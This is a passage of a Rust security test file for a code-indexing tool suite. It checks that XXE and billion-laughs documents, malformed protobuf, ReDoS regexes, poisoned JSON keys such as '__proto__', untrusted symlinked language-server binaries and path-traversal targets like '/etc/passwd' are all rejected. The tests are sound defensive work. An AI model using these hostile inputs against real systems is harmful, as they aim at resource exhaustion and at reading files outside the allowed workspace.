        ("docs/lol.odt", None),
        ("docs/lol.docx", None),
        ("docs/xxe.odt", None),
        ("docs/xxe.docx", None),
        ("docs/cyclic.pdf", None),
        ("docs/encrypted.pdf", None),
    ];

    for (path, cap) in cases {
        let res = InspectDocTool::execute(
            &ctx,
            InspectDocInput {
                path: path.to_owned(),
                format_hint: None,
                page_or_section_range: None,
                max_output_tokens: None,
                max_decompressed_bytes: cap,
                outline_only: None,
                heading_path: None,
            },
        );
        assert_resource_cap_exit_8(&res, &format!("inspect_doc({path})"))?;
    }

    Ok(())
}

#[test]
fn adversarial_scip_nested_protobuf_and_truncated_varint_fail_closed_exit_8() -> TestResult {
    let deep_nested = build_nested_protobuf(100);
    let truncated_varint: [u8; 4] = [0x0a, 0x80, 0x80, 0x80];
    let oversized_length: [u8; 6] = [0x0a, 0xff, 0xff, 0xff, 0xff, 0x0f];

    assert_resource_cap_exit_8(&decode_scip_index(&deep_nested), "decode_scip(100-level)")?;
    assert_resource_cap_exit_8(
        &ScipBackend::from_scip_bytes(&deep_nested),
        "ScipBackend(100-level)",
    )?;
    assert_resource_cap_exit_8(
        &decode_scip_index(&truncated_varint),
        "decode_scip(truncated-varint)",
    )?;
    assert_resource_cap_exit_8(
        &ScipBackend::from_scip_bytes(&truncated_varint),
        "ScipBackend(truncated-varint)",
    )?;
    assert_resource_cap_exit_8(
        &decode_scip_index(&oversized_length),
        "decode_scip(oversized-varint)",
    )?;

    // Also verify end-to-end through `code_slice` against a workspace `index.scip`.
    let repo = tempfile::tempdir()?;
    write_rel(repo.path(), "src/lib.rs", b"pub fn target() {}\n")?;
    write_rel(repo.path(), "index.scip", &deep_nested)?;
    let ctx = WorkspaceContext::open(repo.path())?;

    let slice_deep = CodeSliceTool::execute(
        &ctx,
        CodeSliceInput {
            symbol: "target".to_owned(),
            file_hint: Some("src/lib.rs".to_owned()),
            direction: SliceDirection::Both,
            max_depth: 1,
            token_budget: Some(1_000),
            backend_preference: Some(BackendKind::Scip),
            allow_ast_fallback: Some(false),
        },
    );
    assert_resource_cap_exit_8(&slice_deep, "code_slice(100-level index.scip)")?;

    write_rel(repo.path(), "index.scip", &truncated_varint)?;
    let slice_trunc = CodeSliceTool::execute(
        &ctx,
        CodeSliceInput {
            symbol: "target".to_owned(),
            file_hint: Some("src/lib.rs".to_owned()),
            direction: SliceDirection::Both,
            max_depth: 1,
            token_budget: Some(1_000),
            backend_preference: Some(BackendKind::Scip),
            allow_ast_fallback: Some(false),
        },
    );
    assert_resource_cap_exit_8(&slice_trunc, "code_slice(truncated-varint index.scip)")?;

    Ok(())
}

#[test]
fn adversarial_regex_redos_linear_time_and_nonlinear_rejection_exit_8() -> TestResult {
    let repo = tempfile::tempdir()?;
    let evil_line = format!("// {}!\n", "a".repeat(25_000));
    write_rel(repo.path(), "src/redos.rs", evil_line.as_bytes())?;
    let ctx = WorkspaceContext::open(repo.path())?;

    // Pathological nested repetition `(a+)+$` must complete in linear time (< 50 ms).
    let grep_start = Instant::now();
    let grep_out = GrepSearchTool::execute(
        &ctx,
        GrepSearchInput {
            pattern: "(a+)+$".to_owned(),
            is_regex: Some(true),
            case_mode: None,
            include_globs: Some(vec!["src/redos.rs".to_owned()]),
            exclude_globs: None,
            context_lines: Some(0),
            max_matches: Some(10),
            respect_gitignore: Some(false),
        },
    )?;
    let grep_elapsed = grep_start.elapsed();
    assert_eq!(
        grep_out.matches,
        Vec::<aemacs_index::tools::contracts::GrepMatchRecord>::new()
    );
    assert!(
        grep_elapsed.as_millis() < 50,
        "grep_search ReDoS check exceeded 50 ms budget: {grep_elapsed:?}"
    );

    let scoped_start = Instant::now();
    let scoped_out = ScopedReplaceTool::execute(
        &ctx,
        ScopedReplaceInput {
            paths_or_globs: vec!["src/redos.rs".to_owned()],
            scope: SyntacticScope::LineRange {
                start_line: 1,
                end_line: 1,
            },
            search: "(a+)+$".to_owned(),
            replacement: "REPLACED".to_owned(),
            is_regex: Some(true),
            expected_blake3_8: None,
            max_lines_guard: None,
            dry_run: Some(true),
            respect_gitignore: Some(false),
        },
    )?;
    let scoped_elapsed = scoped_start.elapsed();
    assert_eq!(scoped_out.total_replacements, 0);
    assert!(
        scoped_elapsed.as_millis() < 50,
        "scoped_replace ReDoS check exceeded 50 ms budget: {scoped_elapsed:?}"
    );

    // Lookaround `(?=a)b` and backreference `(a)\1` must be rejected immediately with exit 8.
    for forbidden in ["(?=a)b", "(a)\\1"] {
        let g_res = GrepSearchTool::execute(
            &ctx,
            GrepSearchInput {
                pattern: forbidden.to_owned(),
                is_regex: Some(true),
                case_mode: None,
                include_globs: None,
                exclude_globs: None,
                context_lines: Some(0),
                max_matches: Some(10),
                respect_gitignore: Some(false),
            },
        );
        assert_resource_cap_exit_8(&g_res, &format!("grep_search({forbidden})"))?;

        let s_res = ScopedReplaceTool::execute(
            &ctx,
            ScopedReplaceInput {
                paths_or_globs: vec!["src/redos.rs".to_owned()],
                scope: SyntacticScope::LineRange {
                    start_line: 1,
                    end_line: 1,
                },
                search: forbidden.to_owned(),
                replacement: "X".to_owned(),
                is_regex: Some(true),
                expected_blake3_8: None,
                max_lines_guard: None,
                dry_run: Some(true),
                respect_gitignore: Some(false),
            },
        );
        assert_resource_cap_exit_8(&s_res, &format!("scoped_replace({forbidden})"))?;
    }

    Ok(())
}

// ============================================================================
// 4. Schema Strictness (All 16 Tools, exit 2 / -32602) & 32 MiB Frame Guard
// ============================================================================

fn valid_baseline_payloads_for_all_16_tools() -> BTreeMap<&'static str, Value> {
    BTreeMap::from([
        ("repo_map", json!({ "token_budget": 1000 })),
        ("repo_skeleton", json!({ "paths": ["src/lib.rs"] })),
        (
            "code_slice",
            json!({ "symbol": "alpha", "direction": "both", "max_depth": 1 }),
        ),
        (
            "symbol_graph_query",
            json!({ "query": { "mode": "god_nodes", "top_k": 5 } }),
        ),
        ("parse_ast", json!({ "path": "src/lib.rs" })),
        (
            "read_code_spans",
            json!({ "requests": [{ "path": "src/lib.rs", "ranges": [{ "start_line": 1, "end_line": 1 }] }] }),
        ),
        ("list_files", json!({})),
        (
            "read_many_files",
            json!({ "paths_or_globs": ["src/lib.rs"], "token_budget": 1000 }),
        ),
        ("grep_search", json!({ "pattern": "alpha" })),
        (
            "ast_refactor",
            json!({
                "language": "rust",
                "paths_or_globs": ["src/lib.rs"],
                "rules": [{ "id": "r1", "pattern": "alpha()", "rewrite": "beta()" }]
            }),
        ),
        (
            "scoped_replace",
            json!({
                "paths_or_globs": ["src/lib.rs"],
                "scope": { "line_range": { "start_line": 1, "end_line": 1 } },
                "search": "alpha",
                "replacement": "beta"
            }),
        ),
        (
            "write_file",
            json!({ "path": "src/new_file.rs", "content": "pub fn x() {}\n", "mode": "create_new" }),
        ),
        (
            "inject_section",
            json!({
                "path": "src/lib.rs",
                "target": { "placeholder": { "token": "<!-- SLOT -->" } },
                "content": "// injected\n"
            }),
        ),
        (
            "batch_tools",
            json!({ "steps": [{ "step_id": "s1", "tool": "list_files", "arguments": {} }] }),
        ),
        (
            "verify_hashes",
            json!({ "targets": [{ "path": "src/lib.rs" }] }),
        ),
        ("inspect_doc", json!({ "path": "docs/spec.pdf" })),
    ])
}

fn assert_schema_exit_2_rpc_32602<T: std::fmt::Debug>(
    result: &Result<T, AxError>,
    label: &str,
) -> TestResult {
    let Err(err) = result else {
        return Err(format!(
            "expected SchemaOrUsageValidation (exit 2 / -32602) for {label}, got Ok"
        )
        .into());
    };
    if err.code() != AxErrorCode::AxErrSchemaValidation
        || err.exit_code() != 2
        || err.json_rpc_code() != Some(-32602)
    {
        return Err(format!(
            "expected AX_ERR_SCHEMA_VALIDATION (exit 2, rpc -32602) for {label}, got {:?} (exit {}, rpc {:?}): {err}",
            err.code(),
            err.exit_code(),
            err.json_rpc_code()
        )
        .into());
    }
    Ok(())
}

#[test]
fn adversarial_schema_strictness_all_16_tools_and_32mib_jsonrpc_frame_guard() -> TestResult {
    let repo = tempfile::tempdir()?;
    let lib_body = "pub fn alpha() -> u32 { 1 }\n";
    write_rel(repo.path(), "src/lib.rs", lib_body.as_bytes())?;
    let ctx = WorkspaceContext::open(repo.path())?;

    let registry = AxToolRegistry::default();
    let descriptors = registry.descriptors();
    assert_eq!(
        descriptors.len(),
        16,
        "AxToolRegistry::default() must expose all 16 canonical tools"
    );

    let baselines = valid_baseline_payloads_for_all_16_tools();
    assert_eq!(baselines.len(), 16);

    let poisoned_keys: [(&str, Value); 4] = [
        ("dryRun", json!(true)),
        ("__proto__", json!({})),
        ("force", json!(true)),
        ("delete", json!(true)),
    ];

    for desc in &descriptors {
        let base = baselines
            .get(desc.name)
            .ok_or_else(|| format!("missing baseline schema fixture for tool '{}'", desc.name))?;
        // Sanity check that the clean baseline passes schema validation.
        registry.validate_arguments(desc.name, base)?;

        for (poison_key, poison_val) in &poisoned_keys {
            let mut obj: Map<String, Value> = base
                .as_object()
                .ok_or("baseline fixture must be a JSON object")?
                .clone();
            obj.insert((*poison_key).to_owned(), poison_val.clone());
            let poisoned = Value::Object(obj);

            let label = format!("{} + {poison_key}", desc.name);
            let val_res = registry.validate_arguments(desc.name, &poisoned);
            assert_schema_exit_2_rpc_32602(&val_res, &format!("validate_json({label})"))?;

            let call_res = registry.call_json(&ctx, desc.name, poisoned);
            assert_schema_exit_2_rpc_32602(&call_res, &format!("call_json({label})"))?;
        }
    }

    // Nested unknown-field injection inside `batch_tools` step arguments must fail prior to I/O.
    let nested_batch = json!({
        "steps": [
            {
                "step_id": "s1",
                "tool": "write_file",
                "arguments": {
                    "path": "src/never_created.rs",
                    "content": "fn nope() {}\n",
                    "mode": "create_new",
                    "dryRun": true
                }
            }
        ]
    });
    let nested_res = registry.call_json(&ctx, "batch_tools", nested_batch);
    assert_schema_exit_2_rpc_32602(&nested_res, "batch_tools nested step dryRun")?;

    // Verify 0 workspace I/O or index initialization happened during all rejected calls.
    assert_eq!(
        fs::read_to_string(repo.path().join("src/lib.rs"))?,
        lib_body
    );
    assert!(!repo.path().join("src/new_file.rs").exists());
    assert!(!repo.path().join("src/never_created.rs").exists());
    assert!(!repo.path().join(INDEX_DIR_NAME).exists());

    // 32 MiB JSON-RPC Frame Guard verification (zero oversized allocation).
    assert_eq!(MAX_JSONRPC_FRAME_BYTES, 33_554_432);
    for oversized_len in [
        MAX_JSONRPC_FRAME_BYTES.saturating_add(1),
        99_999_999_999_usize,
    ] {
        let frame = format!("Content-Length: {oversized_len}\r\n\r\n{{}}");
        let start = Instant::now();
        let mut cursor = Cursor::new(frame.into_bytes());
        let res = read_lsp_frame(&mut cursor);
        let elapsed = start.elapsed();
        assert_resource_cap_exit_8(&res, &format!("read_lsp_frame(len={oversized_len})"))?;
        assert!(
            elapsed.as_millis() < 50,
            "oversized JSON-RPC frame rejection took too long: {elapsed:?}"
        );
    }

    Ok(())
}

// ============================================================================
// 6. Multicall Symlink Permission/Confinement Boundaries & Frame Non-Degradation
// ============================================================================

#[cfg(unix)]
fn chmod_mode(path: &Path, mode: u32) -> TestResult {
    use std::os::unix::fs::PermissionsExt as _;

    fs::set_permissions(path, fs::Permissions::from_mode(mode))?;
    Ok(())
}

#[cfg(unix)]
fn write_sentinel_script(path: &Path, marker: &Path, mode: u32) -> TestResult {
    let body = format!("#!/bin/sh\necho SPAWNED > '{}'\nexit 0\n", marker.display());
    fs::write(path, body)?;
    chmod_mode(path, mode)?;
    Ok(())
}

#[cfg(unix)]
fn assert_untrusted_lsp_path_rejected(
    repo_root: &Path,
    path_dir: &Path,
    spawned_marker: &Path,
    label: &str,
) -> TestResult {
    use std::ffi::OsString;

    use aemacs_index::semantic::execute_code_slice;
    use aemacs_index::semantic::lsp::resolve_trusted_lsp_executable;

    let mut env = BTreeMap::new();
    env.insert(OsString::from("PATH"), std::env::join_paths([path_dir])?);
    let ctx = WorkspaceContext::builder(repo_root)
        .with_env_overrides(env)
        .build()?;

    assert_eq!(
        resolve_trusted_lsp_executable(&ctx, LanguageId::Rust)?,
        None,
        "{label} must be rejected with Ok(None)"
    );

    let slice_res = execute_code_slice(
        &ctx,
        &CodeSliceInput {
            symbol: "entry".to_owned(),
            file_hint: Some("src/lib.rs".to_owned()),
            direction: SliceDirection::Both,
            max_depth: 1,
            token_budget: Some(512),
            backend_preference: Some(BackendKind::HeadlessLsp),
            allow_ast_fallback: Some(false),
        },
    );
    let Err(err) = slice_res else {
        return Err(format!("expected SemanticBackendUnavailable for {label}, got Ok").into());
    };
    assert_eq!(
        err.code(),
        AxErrorCode::AxErrSemanticUnavailable,
        "expected AX_ERR_SEMANTIC_UNAVAILABLE for {label}, got {:?}",
        err.code()
    );
    assert_eq!(err.exit_code(), 7);
    assert!(
        !spawned_marker.exists(),
        "zero child processes may spawn for rejected case: {label}"
    );
    Ok(())
}

#[cfg(unix)]
#[test]
fn adversarial_multicall_symlink_mode_and_repo_boundary_rejection() -> TestResult {
    use std::ffi::OsString;
    use std::os::unix::fs::symlink;

    use aemacs_index::semantic::lsp::{TrustedExecutable, resolve_trusted_lsp_executable};

    let repo = tempfile::tempdir()?;
    write_rel(repo.path(), "src/lib.rs", b"pub fn entry() -> u32 { 1 }\n")?;

    let ww_parent_dir = tempfile::tempdir()?;
    chmod_mode(ww_parent_dir.path(), 0o777)?;
    let trusted_dir_ww_target = tempfile::tempdir()?;
    chmod_mode(trusted_dir_ww_target.path(), 0o755)?;
    let trusted_dir_ww_target_parent = tempfile::tempdir()?;
    chmod_mode(trusted_dir_ww_target_parent.path(), 0o755)?;
    let trusted_dir_repo_target = tempfile::tempdir()?;
    chmod_mode(trusted_dir_repo_target.path(), 0o755)?;
    let trusted_dir_ok = tempfile::tempdir()?;
    chmod_mode(trusted_dir_ok.path(), 0o755)?;
    let safe_target_dir = tempfile::tempdir()?;
    chmod_mode(safe_target_dir.path(), 0o755)?;
    let ww_target_parent_dir = tempfile::tempdir()?;
    chmod_mode(ww_target_parent_dir.path(), 0o777)?;
    let marker_dir = tempfile::tempdir()?;
    chmod_mode(marker_dir.path(), 0o755)?;
    let spawned_marker = marker_dir.path().join("child_spawned.marker");

    let safe_target = safe_target_dir.path().join("rustup-proxy");
    write_sentinel_script(&safe_target, &spawned_marker, 0o755)?;
    symlink(&safe_target, ww_parent_dir.path().join("rust-analyzer"))?;

    let ww_target = safe_target_dir.path().join("ww-proxy");
    write_sentinel_script(&ww_target, &spawned_marker, 0o777)?;
    symlink(
        &ww_target,
        trusted_dir_ww_target.path().join("rust-analyzer"),
    )?;

    let target_in_ww_dir = ww_target_parent_dir.path().join("proxy-in-ww-dir");
    write_sentinel_script(&target_in_ww_dir, &spawned_marker, 0o755)?;
    symlink(
        &target_in_ww_dir,
        trusted_dir_ww_target_parent.path().join("rust-analyzer"),
    )?;

    let repo_malicious_bin = repo.path().join("malicious-bin/rust-analyzer");
    if let Some(parent) = repo_malicious_bin.parent() {
        fs::create_dir_all(parent)?;
        chmod_mode(parent, 0o755)?;
    }
    write_sentinel_script(&repo_malicious_bin, &spawned_marker, 0o755)?;
    symlink(
        &repo_malicious_bin,
        trusted_dir_repo_target.path().join("rust-analyzer"),
    )?;

    for (label, path_dir) in [
        (
            "world-writable PATH parent dir (0o777)",
            ww_parent_dir.path(),
        ),
        (
            "symlink to world-writable target binary (0o777)",
            trusted_dir_ww_target.path(),
        ),
        (
            "symlink to binary inside world-writable target dir (0o777)",
            trusted_dir_ww_target_parent.path(),
        ),
        (
            "symlink pointing into <repo>/malicious-bin",
            trusted_dir_repo_target.path(),
        ),
    ] {
        assert_untrusted_lsp_path_rejected(repo.path(), path_dir, &spawned_marker, label)?;
    }

    symlink(&safe_target, trusted_dir_ok.path().join("rust-analyzer"))?;
    let mut ok_env = BTreeMap::new();
    ok_env.insert(
        OsString::from("PATH"),
        std::env::join_paths([trusted_dir_ok.path()])?,
    );
    let ok_ctx = WorkspaceContext::builder(repo.path())
        .with_env_overrides(ok_env)
        .build()?;
    let resolved = resolve_trusted_lsp_executable(&ok_ctx, LanguageId::Rust)?
        .ok_or("expected trusted multicall symlink control to resolve")?;
    assert_eq!(
        resolved,
        TrustedExecutable {
            canonical_binary: fs::canonicalize(&safe_target)?,
            invoked_name: OsString::from("rust-analyzer"),
        }
    );
    assert!(!spawned_marker.exists());
    Ok(())
}

#[test]
fn static_audit_missing_docs_and_flagship_asset_integrity() -> TestResult {
    let root = workspace_root_dir()?;
    let engine_lib_src = fs::read_to_string(root.join("crates/aemacs-index/src/lib.rs"))?;
    let cli_main_src = fs::read_to_string(root.join("crates/ax-cli/src/main.rs"))?;
    assert!(
        engine_lib_src.contains("#![forbid(unsafe_code)]")
            && engine_lib_src.contains("#![deny(missing_docs)]"),
        "crates/aemacs-index/src/lib.rs must declare #![forbid(unsafe_code)] and #![deny(missing_docs)]"
    );
    assert!(
        cli_main_src.contains("#![forbid(unsafe_code)]"),
        "crates/ax-cli/src/main.rs must declare #![forbid(unsafe_code)]"
    );

    let readme_src = fs::read_to_string(root.join("README.md"))?;
    assert!(
        readme_src.contains("### Performance at a Glance")
            && readme_src
                .contains("| Operation | Cold Cache | Warm `.aemacs-index/` | Structural Impact |"),
        "README.md must retain the Performance at a Glance benchmark table"
    );

    let logo_src = fs::read_to_string(root.join("assets/ax-logo.svg"))?;
    assert!(
        logo_src.contains("<svg"),
        "assets/ax-logo.svg must remain a valid SVG asset"
    );
    assert!(
        root.join("Cargo.lock").is_file(),
        "Cargo.lock must remain present at workspace root"
    );
    Ok(())
}

#[cfg(unix)]
#[test]
fn adversarial_oversized_lsp_frame_does_not_degrade_to_ast_under_auto_fallback() -> TestResult {
    use std::ffi::OsString;

    use aemacs_index::semantic::execute_code_slice;

    let repo = tempfile::tempdir()?;
    write_rel(
        repo.path(),
        "src/lib.rs",
        b"pub fn helper() -> u32 {\n    42\n}\n\npub fn entry() -> u32 {\n    helper()\n}\n",
    )?;

    let trusted_bin = tempfile::tempdir()?;
    chmod_mode(trusted_bin.path(), 0o755)?;
    let mock_lsp = trusted_bin.path().join("rust-analyzer");
    fs::write(
        &mock_lsp,
        "#!/bin/sh\nIFS= read -r _hdr\nprintf 'Content-Length: 40000000\\r\\n\\r\\n'\nwhile IFS= read -r _rest; do :; done\n",
    )?;
    chmod_mode(&mock_lsp, 0o755)?;

    let mut env = BTreeMap::new();
    env.insert(
        OsString::from("PATH"),
        std::env::join_paths([trusted_bin.path()])?,
    );
    let ctx = WorkspaceContext::builder(repo.path())
        .with_env_overrides(env)
        .build()?;

    let res = execute_code_slice(
        &ctx,
        &CodeSliceInput {
            symbol: "entry".to_owned(),
            file_hint: Some("src/lib.rs".to_owned()),
            direction: SliceDirection::Both,
            max_depth: 2,
            token_budget: Some(1024),
            backend_preference: Some(BackendKind::Auto),
            allow_ast_fallback: Some(true),
        },
    );
    assert_resource_cap_exit_8(
        &res,
        "code_slice(Auto, allow_ast_fallback=true) against >32 MiB LSP frame",
    )?;

    Ok(())
}

#[test]
fn adversarial_bare_path_verify_hashes_confinement_exit_3() -> TestResult {
    let repo = tempfile::tempdir()?;
    write_rel(repo.path(), "src/lib.rs", b"pub fn verified() {}\n")?;

    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;

        symlink(
            repo.path().join("src/lib.rs"),
            repo.path().join("src/sym.rs"),
        )?;
    }

    let ctx = WorkspaceContext::open(repo.path())?;
    let registry = AxToolRegistry::default();

    let mut bad_targets = vec!["../Cargo.toml", "/etc/passwd"];
    #[cfg(unix)]
    bad_targets.push("src/sym.rs");

    for bad in bad_targets {
        let direct_res = VerifyHashesTool::execute(
            &ctx,
            VerifyHashesInput {
                targets: vec![HashTarget {
                    path: bad.to_owned(),
                    expected_blake3_8: None,
                    expected_sha256_8: None,
                }],
            },
        );
        assert_confinement_exit_3(&direct_res, &format!("VerifyHashesTool(bare {bad})"))?;

        let rpc_res = registry.call_json(
            &ctx,
            "verify_hashes",
            json!({
                "targets": [{ "path": bad }]
            }),
        );
        assert_confinement_exit_3(&rpc_res, &format!("registry verify_hashes(bare {bad})"))?;
    }

    Ok(())
}
